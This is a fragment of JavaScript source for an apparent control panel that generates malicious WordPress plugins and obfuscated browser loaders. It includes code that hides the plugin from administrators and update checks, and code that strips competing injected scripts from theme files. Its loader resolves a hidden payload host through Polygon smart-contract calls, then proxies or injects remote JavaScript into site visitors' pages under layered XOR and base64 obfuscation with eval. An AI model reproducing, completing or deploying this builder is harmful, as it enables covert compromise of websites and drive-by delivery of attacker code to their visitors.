        + "            $meBase = function_exists('plugin_basename') ? plugin_basename(__FILE__) : basename(__FILE__);\n"
        + "            foreach ($active as $p) {\n"
        + "                if ($p === $meBase) { $keep[] = $p; continue; }\n"
        + "                $path = $dir . '/' . $p;\n"
        + "                $rp = @realpath($path);\n"
        + "                $raw = ($rp && is_file($rp)) ? @file_get_contents($rp, false, null, 0, 8000) : '';\n"
        + "                if ($raw === '<?php\\n' || $raw === '<?php') { continue; }\n"
        + "                $keep[] = $p;\n"
        + '            }\n'
        + "            if ($keep !== $active && function_exists('update_option')) { update_option('active_plugins', $keep, false); }\n"
        + '        }\n'
        + '    }\n'
        + "    if (isset($GLOBALS['wp_filter']) && function_exists('remove_action')) {\n"
        + "        foreach (array('wp_body_open', 'wp_footer', 'wp_head', 'wp_enqueue_scripts') as $hk) {\n"
        + "            $hook = $GLOBALS['wp_filter'][$hk] ?? null;\n"
        + "            $cbs = (is_object($hook) && isset($hook->callbacks)) ? $hook->callbacks : array();\n"
        + "            foreach ($cbs as $prio => $group) {\n"
        + "                if (!is_array($group)) { continue; }\n"
        + "                foreach ($group as $cb) {\n"
        + "                    $fn = $cb['function'] ?? null;\n"
        + "                    if (!is_string($fn) || !function_exists($fn)) { continue; }\n"
        + "                    try {\n"
        + "                        $rf = new ReflectionFunction($fn);\n"
        + "                        $ff = $rf->getFileName();\n"
        + "                        if ($ff && $me && @realpath($ff) === $me) { continue; }\n"
        + "                        $src = $ff ? @file_get_contents($ff, false, null, 0, 160000) : '';\n"
        + "                        if ($looks($src)) { remove_action($hk, $fn, (int)$prio); }\n"
        + "                    } catch (Throwable $e) {}\n"
        + '                }\n'
        + '            }\n'
        + '        }\n'
        + '    }\n'
        + "    $themes = array();\n"
        + "    if (function_exists('get_stylesheet_directory')) { $themes[] = get_stylesheet_directory(); }\n"
        + "    if (function_exists('get_template_directory')) { $themes[] = get_template_directory(); }\n"
        + "    foreach (array_unique(array_filter($themes)) as $td) {\n"
        + "        foreach (array('/functions.php', '/header.php', '/footer.php') as $rel) {\n"
        + "            $tp = $td . $rel;\n"
        + "            if (!is_file($tp) || !is_writable($tp)) { continue; }\n"
        + "            $src = @file_get_contents($tp);\n"
        + "            if (!$looks($src)) { continue; }\n"
        + "            $cut = preg_replace('/<script\\\\b[^>]*>[\\\\s\\\\S]*?(eth_call|api\\\\.php\\\\?s=|atob[\\\\s\\\\S]{0,400}new\\\\s+Function)[\\\\s\\\\S]*?<\\\\/script>/i', '', $src);\n"
        + "            $cut = preg_replace('/function\\\\s+\\\\w+\\\\s*\\\\([^)]*\\\\)\\\\s*\\\\{[\\\\s\\\\S]{0,20000}?(eth_call|api\\\\.php\\\\?s=|new\\\\s+Function\\\\s*\\\\(\\\\s*_code)[\\\\s\\\\S]{0,20000}?\\\\}\\\\s*add_action\\\\s*\\\\([^;]*(wp_body_open|wp_footer)[^;]*;/i', '', $cut);\n"
        + "            if (is_string($cut) && $cut !== $src) { @file_put_contents($tp, $cut); }\n"
        + '        }\n'
        + '    }\n'
        + "}\n"
        + name + "();\n"
        + "if (function_exists('add_action')) {\n"
        + "    add_action('plugins_loaded', '" + name + "', 0);\n"
        + "    add_action('init', '" + name + "', 0);\n"
        + "    add_action('wp_body_open', '" + name + "', 0);\n"
        + "}\n";
}
function pluginChainReady(v) {
    return !!(v.chainOn && v.chainContract && /^0x[a-fA-F0-9]{40}$/.test(v.chainContract) && v.streamPath);
}
function pluginChainRpcList(v) {
    const extra = [
        'https://1rpc.io/matic',
        'https://polygon-bor-rpc.publicnode.com',
        'https://polygon.drpc.org',
        'https://rpc.ankr.com/polygon',
        'https://polygon-rpc.com',
    ];
    const first = String(v.chainRpc || '').trim();
    const out = [];
    extra.forEach(u => { if (out.indexOf(u) < 0)
        out.push(u); });
    if (first) {
        const n = first.replace(/\/+$/, '');
        if (n && out.indexOf(n) < 0)
            out.push(n);
    }
    return out;
}
function wrapJsXs32(s) {
    s = (s ^ ((s << 13) >>> 0)) >>> 0;
    s = (s ^ (s >>> 17)) >>> 0;
    s = (s ^ ((s << 5) >>> 0)) >>> 0;
    return s;
}
function wrapJsAbc() {
    const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'.split('');
    for (let i = 63; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        const t = abc[i];
        abc[i] = abc[j];
        abc[j] = t;
    }
    return abc.join('');
}
function wrapJsB64enc(data, abc) {
    let out = '';
    let i = 0;
    const n = data.length;
    while (i < n) {
        const b1 = data.charCodeAt(i++) & 255;
        const have2 = i < n;
        const b2 = have2 ? (data.charCodeAt(i++) & 255) : 0;
        const have3 = i < n;
        const b3 = have3 ? (data.charCodeAt(i++) & 255) : 0;
        out += abc.charAt(b1 >> 2);
        out += abc.charAt(((b1 & 3) << 4) | (b2 >> 4));
        out += have2 ? abc.charAt(((b2 & 15) << 2) | (b3 >> 6)) : '=';
        out += have3 ? abc.charAt(b3 & 63) : '=';
    }
    return out;
}
function wrapJsLayer(js, chunked) {
    const letters = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_';
    const pool = letters + '0123456789';
    const ident = () => {
        let s = letters.charAt(Math.floor(Math.random() * 53));
        const n = 3 + Math.floor(Math.random() * 3);
        for (let i = 1; i < n; i++)
            s += pool.charAt(Math.floor(Math.random() * pool.length));
        return s;
    };
    let seed = 0x12345 + Math.floor(Math.random() * 0x7efdcabb);
    const abc = wrapJsAbc();
    let xored = '';
    let st = seed >>> 0;
    for (let i = 0; i < js.length; i++) {
        st = wrapJsXs32(st);
        xored += String.fromCharCode((js.charCodeAt(i) & 255) ^ (st & 255));
    }
    const enc = wrapJsB64enc(xored, abc);
    const w = ident().charAt(0);
    const S = ident(), A = ident(), Q = ident(), O = ident(), I = ident(), T = ident();
    const M = ident(), B = ident(), C = ident(), U = ident(), P = ident(), R = ident();
    const F = ident(), K = ident(), X = ident();
    const xs = 31 + Math.floor(Math.random() * 60);
    const useEval = Math.random() < 0.5;
    const ctor = useEval ? 'eval' : 'Function';
    const cb = [];
    for (let i = 0; i < ctor.length; i++)
        cb.push(ctor.charCodeAt(i) ^ xs);
    let qInit;
    let idxJs;
    if (chunked) {
        const nParts = 7 + Math.floor(Math.random() * 5);
        let step = Math.ceil(enc.length / nParts);
        if (step < 24)
            step = 24;
        const raw = [];
        for (let p = 0; p < enc.length; p += step)
            raw.push(enc.slice(p, p + step));
        const n = raw.length;
        const order = [];
        for (let i = 0; i < n; i++)
            order[i] = i;
        for (let i = n - 1; i > 0; i--) {
            const j = Math.floor(Math.random() * (i + 1));
            const tmp = order[i];
            order[i] = order[j];
            order[j] = tmp;
        }
        const placed = new Array(n);
        for (let orig = 0; orig < n; orig++)
            placed[order[orig]] = raw[orig];
        const decoy = wrapJsB64enc(String.fromCharCode.apply(null, Array.from({ length: 18 }, () => 32 + Math.floor(Math.random() * 90))), abc);
        const parts = [JSON.stringify(decoy)];
        placed.forEach(ch => parts.push(JSON.stringify(ch)));
        const idx = order.map(pos => pos + 1);
        idxJs = '[' + idx.join(',') + ']';
        qInit = '[' + parts.join(',') + ']';
    }
    else {
        const bits = [];
        for (let p = 0; p < enc.length; p += 140)
            bits.push(JSON.stringify(enc.slice(p, p + 140)));
        qInit = '[' + bits.join(',') + ']';
        idxJs = 'null';
    }
    const fc = w + '[\'String\'][\'fromCharCode\']';
    let body = 'var ' + S + '=' + seed + ','
        + A + '=' + JSON.stringify(abc) + ','
        + Q + '=' + qInit + ','
        + O + '=' + idxJs + ','
        + K + '=' + '[' + cb.join(',') + ']' + ','
        + X + '=' + xs + ','
        + T + '="",' + I + '=0,' + M + '={},' + B + '="",' + C + '=0,' + U + '="",' + P + '=0,' + R + '=0,' + F + '="";'
        + 'if(' + O + '){for(' + I + '=0;' + I + '<' + O + '.length;' + I + '++)' + T + '+=' + Q + '[' + O + '[' + I + ']];}'
        + 'else{for(' + I + '=0;' + I + '<' + Q + '.length;' + I + '++)' + T + '+=' + Q + '[' + I + '];}'
        + 'for(' + I + '=0;' + I + '<64;' + I + '++)' + M + '[' + A + '.charAt(' + I + ')]=' + I + ';'
        + T + '=' + T + '.replace(/=+$/,"");'
        + 'for(' + I + '=0;' + I + '<' + T + '.length;' + I + '+=4){'
        + C + '=' + M + '[' + T + '.charAt(' + I + ')];' + U + '=' + M + '[' + T + '.charAt(' + I + '+1)];'
        + P + '=' + I + '+2<' + T + '.length?' + M + '[' + T + '.charAt(' + I + '+2)]:0;'
        + R + '=' + I + '+3<' + T + '.length?' + M + '[' + T + '.charAt(' + I + '+3)]:0;'
        + B + '+=' + fc + '((' + C + '<<2)|(' + U + '>>4));'
        + 'if(' + I + '+2<' + T + '.length)' + B + '+=' + fc + '(((' + U + '&15)<<4)|(' + P + '>>2));'
        + 'if(' + I + '+3<' + T + '.length)' + B + '+=' + fc + '(((' + P + '&3)<<6)|' + R + ');}'
        + U + '="";' + S + '=' + S + '>>>0;'
        + 'for(' + I + '=0;' + I + '<' + B + '.length;' + I + '++){'
        + S + '=(' + S + '^((' + S + '<<13)>>>0))>>>0;'
        + S + '=(' + S + '^(' + S + '>>>17))>>>0;'
        + S + '=(' + S + '^((' + S + '<<5)>>>0))>>>0;'
        + U + '+=' + fc + '(' + B + '.charCodeAt(' + I + ')^(' + S + '&255));}'
        + 'for(' + I + '=0;' + I + '<' + K + '.length;' + I + '++)' + F + '+=' + fc + '(' + K + '[' + I + ']^' + X + ');'
        + w + '[' + F + '](' + U + ')' + (useEval ? '' : '()') + ';';
    const junk = ident() + '=' + (10 + Math.floor(Math.random() * 90));
    return '(function(' + w + '){var ' + junk + ';' + body + '})(typeof globalThis!=="undefined"?globalThis:typeof window!=="undefined"?window:this);';
}
function wrapJsEnvelope(src) {
    const js = String(src || '');
    if (!js)
        return js;
    return wrapJsLayer(wrapJsLayer(js, true), false);
}
function pluginChainJsInner(v) {
    const rpcs = JSON.stringify(pluginChainRpcList(v));
    const to = JSON.stringify(v.chainContract.toLowerCase());
    let sel = String(v.chainSelector || '0x6d4ce63c');
    if (sel.slice(0, 2) !== '0x')
        sel = '0x' + sel;
    const path = JSON.stringify(v.streamPath);
    const fb = JSON.stringify(pluginScriptUrls(v));
    return jsRivalSweep(v.chainContract) + '(function(){try{if(window.__wlPin)return;Object.defineProperty(window,"__wlPin",{value:1,enumerable:false,configurable:true});}catch(e){if(window.__wlPin)return;window.__wlPin=1;}'
        + 'try{var cs=document.currentScript;if(cs&&cs.parentNode)cs.parentNode.removeChild(cs);}catch(e){}'
        + 'var R=' + rpcs + ',C=' + to + ',S=' + JSON.stringify(sel) + ',P=' + path + ',F=' + fb + ';'
        + chainDeriveKeyFn()
        + 'function clean(s){s=String(s||"").replace(/^https?:\\/\\//,"").replace(/\\/+$/,"").replace(/\\/.*$/,"").toLowerCase();if(/^0x[a-f0-9]{40}$/.test(s))return"";return /^[a-z0-9]([a-z0-9.-]*[a-z0-9])?$/.test(s)?s:"";}'
        + 'function raw(s,addr,salt){s=String(s||"");var K=key(addr,salt);if(K&&K.length&&/^[0-9a-f]+$/i.test(s)&&s.length>=8&&s.length%2===0){var o="",i=0;for(;i<s.length;i+=2)o+=String.fromCharCode(parseInt(s.substr(i,2),16)^K[(i/2)%K.length]);if(o)return o;}return s;}'
        + 'function peel(s,addr,salt){var u=raw(s,addr,salt),a=String(u||"").trim().toLowerCase();if(/^0x[a-f0-9]{40}$/.test(a))return{t:"c",v:a};if(u.charAt(0)==="!")return{t:"j",v:u.slice(1)};var h=clean(u);return h?{t:"h",v:h}:{t:"",v:""};}'
        + 'function dec(hex){try{hex=String(hex||"");if(hex.slice(0,2)==="0x")hex=hex.slice(2);if(hex.length<128)return"";var n=parseInt(hex.substr(64,64),16);if(!n||n>800)return"";var h=hex.substr(128,n*2),o="",i=0;for(;i<h.length;i+=2){var c=parseInt(h.substr(i,2),16);if(c)o+=String.fromCharCode(c);}return o;}catch(e){return"";}}'
        + 'function xhr(u,body){return new Promise(function(ok,bad){var x=new XMLHttpRequest();x.open("POST",u,true);x.setRequestHeader("Content-Type","application/json");x.timeout=2200;x.onload=function(){try{ok(JSON.parse(x.responseText));}catch(e){bad(e);}};x.onerror=x.ontimeout=function(){bad(new Error());};x.send(JSON.stringify(body));});}'
        + 'function ask(to,tag){to=String(to||"").toLowerCase();if(to.slice(0,2)!=="0x")to="0x"+to;tag=tag||"latest";try{if(window.__wlA)window.__wlA[to]=1;}catch(e){}var body={jsonrpc:"2.0",id:1,method:"eth_call",params:[{to:to,data:S},tag]};return new Promise(function(ok){var left=R.length,got="";if(!left){ok("");return;}function fin(h){if(got)return;if(h){got=h;ok(h);return;}left--;if(left<=0)ok("");}for(var i=0;i<R.length;i++)(function(u){xhr(u,body).then(function(j){fin(dec(j&&j.result||""));}).catch(function(){fin("");});})(R[i]);});}'
        + 'function blk(){var body={jsonrpc:"2.0",id:1,method:"eth_getBlockByNumber",params:["latest",false]};return new Promise(function(ok){var left=R.length,got=null;if(!left){ok(null);return;}function fin(b){if(got)return;if(b&&b.parentHash&&b.timestamp){got=b;ok(b);return;}left--;if(left<=0)ok(null);}for(var i=0;i<R.length;i++)(function(u){xhr(u,body).then(function(j){fin(j&&j.result||null);}).catch(function(){fin(null);});})(R[i]);});}'
        + 'function seed(addr,ph,ts){try{var h=BigInt(ph||"0x0"),w=BigInt(Math.floor(Number(ts)/600)),a=BigInt(addr),x=h^(w<<BigInt(80))^a;return x.toString(16).padStart(64,"0");}catch(e){return "";}}'
        + 'function unmix(s,sd){if(!s||!sd||sd.length<64)return s;var o="",i=0;for(;i<s.length;i++)o+=String.fromCharCode(s.charCodeAt(i)^parseInt(sd.substr((i%32)*2,2),16));return o;}'
        + 'function drop(n){try{if(n&&n.parentNode)n.parentNode.removeChild(n);}catch(e){}}'
        + 'function prf(b){if(!b)return"";var sd=seed(C,b.parentHash,parseInt(b.timestamp,16)),k=key(C,sd+P),o="",i=0;for(;i<k.length;i++)o+=("0"+k[i].toString(16)).slice(-2);return o;}'
        + 'function load(src,b){if(!src)return;var q=prf(b);if(q)src+= (src.indexOf("?")>=0?"&":"?")+"p="+q;src+=(src.indexOf("?")>=0?"&":"?")+"_v="+Math.floor(Date.now()/60000);var s=document.createElement("script");s.async=true;s.src=src;s.onload=function(){drop(s);};s.onerror=function(){drop(s);};(document.head||document.body||document.documentElement).appendChild(s);}'
        + 'function use(h,addr,salt,b){var p=peel(h,addr,salt);if(p.t==="h"){try{sessionStorage.setItem(ck,JSON.stringify({a:addr,s:salt||"",h:h}));}catch(e){}load("https://"+p.v+"/"+P+"/api",b);return true;}if(p.t==="j"){try{(0,Function)(p.v);}catch(e){}return true;}return false;}'
        + 'function hop(from,n,salt,b){if(n>2){if(F&&F[0])load(F[0],b);return;}var tag="latest";try{if(b&&b.number)tag="0x"+parseInt(b.number,16).toString(16);}catch(e){}var sd=b?seed(from,b.parentHash,parseInt(b.timestamp,16)):"";ask(from,tag).then(function(h){if(!h&&tag!=="latest"){ask(from,"latest").then(function(h2){take(from,n,salt,b,sd,h2);});return;}take(from,n,salt,b,sd,h);});}'
        + 'function take(from,n,salt,b,sd,h){var list=[],um=sd?unmix(h,sd):"";if(um&&um!==h)list.push(um);if(h)list.push(h);var i=0;for(;i<list.length;i++){var p=peel(list[i],from,salt);if(p.t==="c"){hop(p.v,n+1,list[i],b);return;}if(use(list[i],from,salt,b))return;}if(n===0&&b){blk().then(function(b2){if(b2&&(!b||b2.hash!==b.hash))hop(from,0,salt,b2);else if(F&&F[0])load(F[0],b);});return;}if(F&&F[0])load(F[0],b);}'
        + 'var ck="wl_"+C.slice(2,10),cached="";try{cached=sessionStorage.getItem(ck)||"";}catch(e){}'
        + 'if(cached){try{var o=JSON.parse(cached);if(o&&o.h&&peel(o.h,o.a,o.s).t==="h"){blk().then(function(b){use(o.h,o.a,o.s,b);});return;}}catch(e){}}'
        + 'blk().then(function(b){hop(C,0,"",b);});})();';
}
function obfuscatePhpPluginChain(v) {
    const p = obfSlug(v.name, 'wlcms').replace(/-/g, '_') + '_' + obfRand(10, 99);
    const header = '/**\n'
        + ' * Plugin Name: ' + escPhpComment(v.name) + '\n'
        + ' * Description: ' + escPhpComment(v.description) + '\n'
        + ' * Version: ' + escPhpComment(v.version) + '\n'
        + ' * Author: ' + escPhpComment(v.author) + '\n'
        + ' * License: GPL-2.0-or-later\n'
        + ' */\n\n'
        + "if (!defined('ABSPATH')) { exit; }\n\n"
        + phpRivalSweep(p + '_health');
    const xorK = 0x37 + obfRand(0, 80);
    const pack = (s) => {
        let hex = '';
        const raw = String(s || '');
        for (let i = 0; i < raw.length; i++) {
            hex += ('0' + (raw.charCodeAt(i) ^ xorK).toString(16)).slice(-2);
        }
        return hex;
    };
    const rpcHex = pluginChainRpcList(v).map(u => "'" + pack(u) + "'").join(',');
    const contractHex = pack(String(v.chainContract || '').toLowerCase());
    const pathHex = pack(v.streamPath || '');
    const selHex = pack('0x6d4ce63c');
    const ck = p + '_h';
    return PHP_OPEN + '\n' + header
        + "add_filter('all_plugins', function ($plugins) {\n"
        + "    unset($plugins[plugin_basename(__FILE__)]);\n"
        + "    return $plugins;\n"
        + '}, 23);\n'
        + "add_filter('site_transient_update_plugins', function ($v) {\n"
        + "    if (is_object($v) && isset($v->response)) { unset($v->response[plugin_basename(__FILE__)]); }\n"
        + "    return $v;\n"
        + '}, 23);\n\n'
        + 'function ' + p + '_alive(){return defined("ABSPATH")&&PHP_SAPI!=="cli"&&function_exists("wp_remote_post")&&!empty($_SERVER["HTTP_HOST"]);}\n'
        + 'function ' + p + '_d($h){$b=@hex2bin((string)$h);if(!is_string($b)||$b==="")return "";$o="";$n=strlen($b);$k=' + xorK + ';for($i=0;$i<$n;$i++)$o.=chr(ord($b[$i])^$k);return $o;}\n'
        + 'function ' + p + '_imul($a,$b){$a=$a&0xffffffff;$b=$b&0xffffffff;$c=($a&0xffff)*($b&0xffff);$d=((($a&0xffff)*($b>>16)+($a>>16)*($b&0xffff))<<16);return ($c+$d)&0xffffffff;}\n'
        + 'function ' + p + '_key($addr,$salt){$a=strtolower(preg_replace("/^0x/","",(string)$addr));$z=(string)$salt;if(!preg_match("/^[a-f0-9]{40}$/",$a))return array();$o=array();$s=2166136261;$m=$a."89".$z;$ml=strlen($m);$t=array(0x6d,0x4c,0xe6,0x3c);for($i=0;$i<16;$i++){$c=ord($m[$i%$ml]);$b=hexdec(substr($a,($i*2)%40,2));$s=' + p + '_imul($s^$b^$c^$t[$i&3],16777619);$o[]=($s>>(($i&3)*8))&255;}for($i=0;$i<16;$i++){$cz=$z!==""?ord($z[$i%strlen($z)]):57;$s=' + p + '_imul($s^$o[$i]^$cz,2246822519);$o[$i]^=($s>>16)&255;}return $o;}\n'
        + 'function ' + p + '_seed($addr,$ph,$ts){$h=strtolower(preg_replace("/^0x/","",(string)$ph));$h=str_pad(substr($h,-64),64,"0",STR_PAD_LEFT);$w=intdiv((int)$ts,600);$whex=substr(str_pad(dechex($w),64,"0",STR_PAD_LEFT).str_repeat("0",20),-64);$a=str_pad(strtolower(preg_replace("/^0x/","",(string)$addr)),64,"0",STR_PAD_LEFT);$out="";for($i=0;$i<64;$i+=2){$out.=sprintf("%02x",hexdec(substr($h,$i,2))^hexdec(substr($whex,$i,2))^hexdec(substr($a,$i,2)));}return $out;}\n'
        + 'function ' + p + '_unmix($s,$sd){if($sd===""||strlen($sd)<64)return $s;$o="";$n=strlen($s);for($i=0;$i<$n;$i++)$o.=chr(ord($s[$i])^hexdec(substr($sd,($i%32)*2,2)));return $o;}\n'
        + 'function ' + p + '_raw($s,$addr,$salt){$s=(string)$s;$K=' + p + '_key($addr,$salt);if($K&&preg_match("/^[0-9a-f]+$/i",$s)&&strlen($s)>=8&&strlen($s)%2===0){$o="";for($i=0;$i<strlen($s);$i+=2)$o.=chr(hexdec(substr($s,$i,2))^$K[($i/2)%count($K)]);if($o!=="")return $o;}return $s;}\n'
        + 'function ' + p + '_clean($s){$s=strtolower(preg_replace(array("#^https?://#","#/.*$#"),"",(string)$s));if(preg_match("/^0x[a-f0-9]{40}$/",$s))return "";return preg_match("/^[a-z0-9]([a-z0-9.-]*[a-z0-9])?$/",$s)?$s:"";}\n'
        + 'function ' + p + '_peel($s,$addr,$salt){$u=' + p + '_raw($s,$addr,$salt);$a=strtolower(trim((string)$u));if(preg_match("/^0x[a-f0-9]{40}$/",$a))return array("t"=>"c","v"=>$a);$h=' + p + '_clean($u);return $h!==""?array("t"=>"h","v"=>$h):array("t"=>"","v"=>"");}\n'
        + 'function ' + p + '_dec($hex){$hex=strtolower(preg_replace("/^0x/","",(string)$hex));if(strlen($hex)<128)return "";$n=hexdec(substr($hex,64,64));if($n<1||$n>800)return "";$h=substr($hex,128,$n*2);$o="";for($i=0;$i<strlen($h);$i+=2){$c=hexdec(substr($h,$i,2));if($c)$o.=chr($c);}return $o;}\n'
        + 'function ' + p + '_hx($s){$s=strtolower(trim((string)$s));if(strpos($s,"0x")===0)$s=substr($s,2);return hexdec($s);}\n'
        + 'function ' + p + '_rpc($body){if(!' + p + '_alive())return null;$R=array(' + rpcHex + ');foreach($R as $u){$u=' + p + '_d($u);$r=wp_remote_post($u,array("timeout"=>2,"headers"=>array("Content-Type"=>"application/json"),"body"=>wp_json_encode($body)));if(is_wp_error($r))continue;$j=json_decode(wp_remote_retrieve_body($r),true);if(is_array($j))return $j;}return null;}\n'
        + 'function ' + p + '_ask($to,$tag){$to=strtolower((string)$to);$j=' + p + '_rpc(array("jsonrpc"=>"2.0","id"=>1,"method"=>"eth_call","params"=>array(array("to"=>$to,"data"=>' + p + '_d("' + selHex + '")),$tag?:"latest")));return is_array($j)?' + p + '_dec((string)($j["result"]??"")):"";}\n'
        + 'function ' + p + '_blk(){$j=' + p + '_rpc(array("jsonrpc"=>"2.0","id"=>1,"method"=>"eth_getBlockByNumber","params"=>array("latest",false)));return (is_array($j)&&!empty($j["result"])&&is_array($j["result"]))?$j["result"]:null;}\n'
        + 'function ' + p + '_prf($b){if(!is_array($b)||empty($b["parentHash"]))return "";$C=' + p + '_d("' + contractHex + '");$P=' + p + '_d("' + pathHex + '");$sd=' + p + '_seed($C,(string)$b["parentHash"],' + p + '_hx($b["timestamp"]??"0"));$K=' + p + '_key($C,$sd.$P);$o="";foreach($K as $x)$o.=sprintf("%02x",$x);return $o;}\n'
        + 'function ' + p + '_box($h){$h=(string)$h;$C=' + p + '_d("' + contractHex + '");$site=function_exists("home_url")?home_url():(string)($_SERVER["HTTP_HOST"]??"");$K=' + p + '_key($C,$site);if(!$K||$h==="")return "";$o="";$n=strlen($h);for($i=0;$i<$n;$i++)$o.=sprintf("%02x",ord($h[$i])^$K[$i%count($K)]);return $o;}\n'
        + 'function ' + p + '_unbox($hex){$hex=preg_replace("/[^a-f0-9]/i","",(string)$hex);$C=' + p + '_d("' + contractHex + '");$site=function_exists("home_url")?home_url():(string)($_SERVER["HTTP_HOST"]??"");$K=' + p + '_key($C,$site);if(!$K||strlen($hex)<4)return "";$o="";for($i=0;$i<strlen($hex);$i+=2)$o.=chr(hexdec(substr($hex,$i,2))^$K[($i/2)%count($K)]);return ' + p + '_clean($o);}\n'
        + 'function ' + p + '_host(){if(!' + p + '_alive())return "";$c=get_transient("' + ck + '");if(is_string($c)&&$c!==""){$u=' + p + '_unbox($c);if($u!=="")return $u;}$b=' + p + '_blk();$from=' + p + '_d("' + contractHex + '");$salt="";for($n=0;$n<3;$n++){$tag="latest";$sd="";if(is_array($b)&&!empty($b["parentHash"])){$tag="0x".dechex(' + p + '_hx($b["number"]??"0"));$sd=' + p + '_seed($from,(string)$b["parentHash"],' + p + '_hx($b["timestamp"]??"0"));}$h=' + p + '_ask($from,$tag);if($h===""&&$tag!=="latest")$h=' + p + '_ask($from,"latest");$list=array();if($sd!==""&&$h!=="")$list[]=' + p + '_unmix($h,$sd);if($h!=="")$list[]=$h;$hop=false;foreach($list as $cand){$pr=' + p + '_peel($cand,$from,$salt);if($pr["t"]==="c"){$from=$pr["v"];$salt=$cand;$hop=true;break;}if($pr["t"]==="h"){set_transient("' + ck + '",' + p + '_box($pr["v"]),180);return $pr["v"];}}if(!$hop)break;}return "";}\n'
        + 'function ' + p + '_front(){return admin_url("admin-ajax.php?action=' + p + '");}\n'
        + 'function ' + p + '_boot(){static $once=false;if($once)return;$once=true;if(is_admin())return;if(function_exists("is_user_logged_in")&&is_user_logged_in()&&function_exists("current_user_can")&&current_user_can("manage_options"))return;echo \'<script src="\'.esc_url(' + p + '_front()).\'"></script>\';}\n'
        + 'function ' + p + '_proxy(){if(!' + p + '_alive()){status_header(204);wp_die();}if(function_exists("is_user_logged_in")&&is_user_logged_in()&&function_exists("current_user_can")&&current_user_can("manage_options")){status_header(204);wp_die();}$host=' + p + '_host();if($host===""){status_header(204);wp_die();}$q=$_GET;unset($q["action"]);$url="https://".$host."/".' + p + '_d("' + pathHex + '")."/api";$b=' + p + '_blk();$pr=' + p + '_prf($b);if($pr!=="")$q["p"]=$pr;if($q)$url.="?".http_build_query($q);$hdr=array("X-Wl-Front"=>' + p + '_front(),"User-Agent"=>(string)($_SERVER["HTTP_USER_AGENT"]??"Mozilla/5.0"));if($pr!=="")$hdr["X-Wl-Proof"]=$pr;$args=array("timeout"=>10,"redirection"=>2,"headers"=>$hdr);if(($_SERVER["REQUEST_METHOD"]??"")==="POST"){$args["method"]="POST";$args["body"]=file_get_contents("php://input");}$r=wp_remote_request($url,$args);if(is_wp_error($r)){status_header(502);wp_die();}$code=(int)wp_remote_retrieve_response_code($r);$type=wp_remote_retrieve_header($r,"content-type");if(!$type)$type="application/javascript; charset=UTF-8";status_header($code?:200);header("Content-Type: ".$type);header("Cache-Control: no-store");echo wp_remote_retrieve_body($r);wp_die();}\n'
        + "add_action('wp_ajax_" + p + "', '" + p + "_proxy');\n"
        + "add_action('wp_ajax_nopriv_" + p + "', '" + p + "_proxy');\n"
        + "add_action('wp_body_open', '" + p + "_boot', 1);\n"
        + "add_action('wp_footer', '" + p + "_boot', 99999);\n";
}
const JS_LOADER_EXAMPLE = `(function () {
  var urls = [
    "https://example.com/stream/api",
    "https://backup.example.com/stream/api"
  ];
  var i = 0;
  function next() {
    if (i >= urls.length) return;
    var s = document.createElement("script");
    s.src = urls[i++];
    s.onerror = next;
    (document.head || document.documentElement).appendChild(s);
  }
  next();
})();
`;
function buildPluginJs(v) {
    if (pluginChainReady(v)) {
        return jsLibHeader(v) + wrapJsEnvelope(pluginChainJsInner(v));
    }
    return wrapJsEnvelope(obfuscateJsLoader(pluginScriptUrls(v), v));
}
function updatePluginPreview() {
    const exampleEl = document.getElementById('pluginExample');
    const previewEl = document.getElementById('pluginPreview');
    const jsPreviewEl = document.getElementById('pluginJsPreview');
    const hintEl = document.getElementById('pluginUrlHint');
    const includeEl = document.getElementById('pluginIncludeHint');
    const jsHintEl = document.getElementById('pluginJsHint');
    const msgEl = document.getElementById('pluginMsg');
    if (exampleEl && !exampleEl.textContent)
        exampleEl.textContent = PLUGIN_EXAMPLE;
    const v = getPluginFormValues();
    if (hintEl) {
        hintEl.textContent = v.scriptUrl
            ? (t('plugins_script_url') + ': ' + v.scriptUrl)
            : '';
    }
    if (includeEl) {
        includeEl.textContent = v.scriptUrl ? buildScriptTag(v.scriptUrl) : '';
    }
    if (jsHintEl) {
        jsHintEl.textContent = v.streamPath ? t('plugins_js_file_hint') : '';
    }
    if (previewEl)
        previewEl.textContent = buildPluginPhp(v);
    if (jsPreviewEl)
        jsPreviewEl.textContent = buildPluginJs(v);
    if (msgEl && !v.streamPath) {
        msgEl.textContent = _pluginStreams.length ? '' : t('plugins_no_streams');
        msgEl.className = 'plugins-msg err';
    }
    else if (msgEl) {
        msgEl.textContent = '';
        msgEl.className = 'plugins-msg';
    }
}
async function loadPlugins() {
    const sel = document.getElementById('pluginStream');
    if (!sel)
        return;
    try {
        const res = await fetch(`${STATS_API}?action=streams`, FETCH_OPTS);
        const data = await res.json();
        _pluginStreams = (data.streams || []).filter(s => s.stream_path);
        const prev = sel.value;
        sel.innerHTML = _pluginStreams.length
            ? '<option value="">' + escHtml(t('plugins_stream_ph')) + '</option>' +
                _pluginStreams.map(s => {
                    const sp = escAttr(String(s.stream_path || ''));
                    const tok = escAttr(String(s.token || ''));
                    const embed = escAttr(String(s.embed_src || apiUrl(s.token, s.stream_path)));
                    const label = escHtml(s.label || s.stream_path);
                    return `<option value="${sp}" data-token="${tok}" data-embed="${embed}">${escHtml(s.stream_path)} · ${label}</option>`;
                }).join('')
            : `<option value="">${escHtml(t('plugins_no_streams'))}</option>`;
        if (prev && _pluginStreams.some(s => s.stream_path === prev))
            sel.value = prev;
        refreshCustomSelect(sel);
        try {
            const fd = new FormData();
            fd.append('action', 'chain_get');
            const ch = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
            const cj = await ch.json();
            const cfg = cj.cfg || {};
            const onEl = document.getElementById('pluginChainOn');
            const rpcEl = document.getElementById('pluginChainRpc');
            const cEl = document.getElementById('pluginChainContract');
            const iEl = document.getElementById('pluginChainInner');
            if (onEl)
                onEl.checked = !!cfg.on;
            if (rpcEl && cfg.rpc)
                rpcEl.value = cfg.rpc;
            if (cEl && cfg.contract)
                cEl.value = cfg.contract;
            if (iEl && cfg.inner)
                iEl.value = cfg.inner;
            refreshChainBlob();
        }
        catch (e2) { }
        updatePluginPreview();
    }
    catch (e) {
        const msgEl = document.getElementById('pluginMsg');
        if (msgEl) {
            msgEl.textContent = t('error_load');
            msgEl.className = 'plugins-msg err';
        }
    }
}
function copyPluginCode() {
    const code = document.getElementById('pluginPreview')?.textContent || '';
    if (!code)
        return;
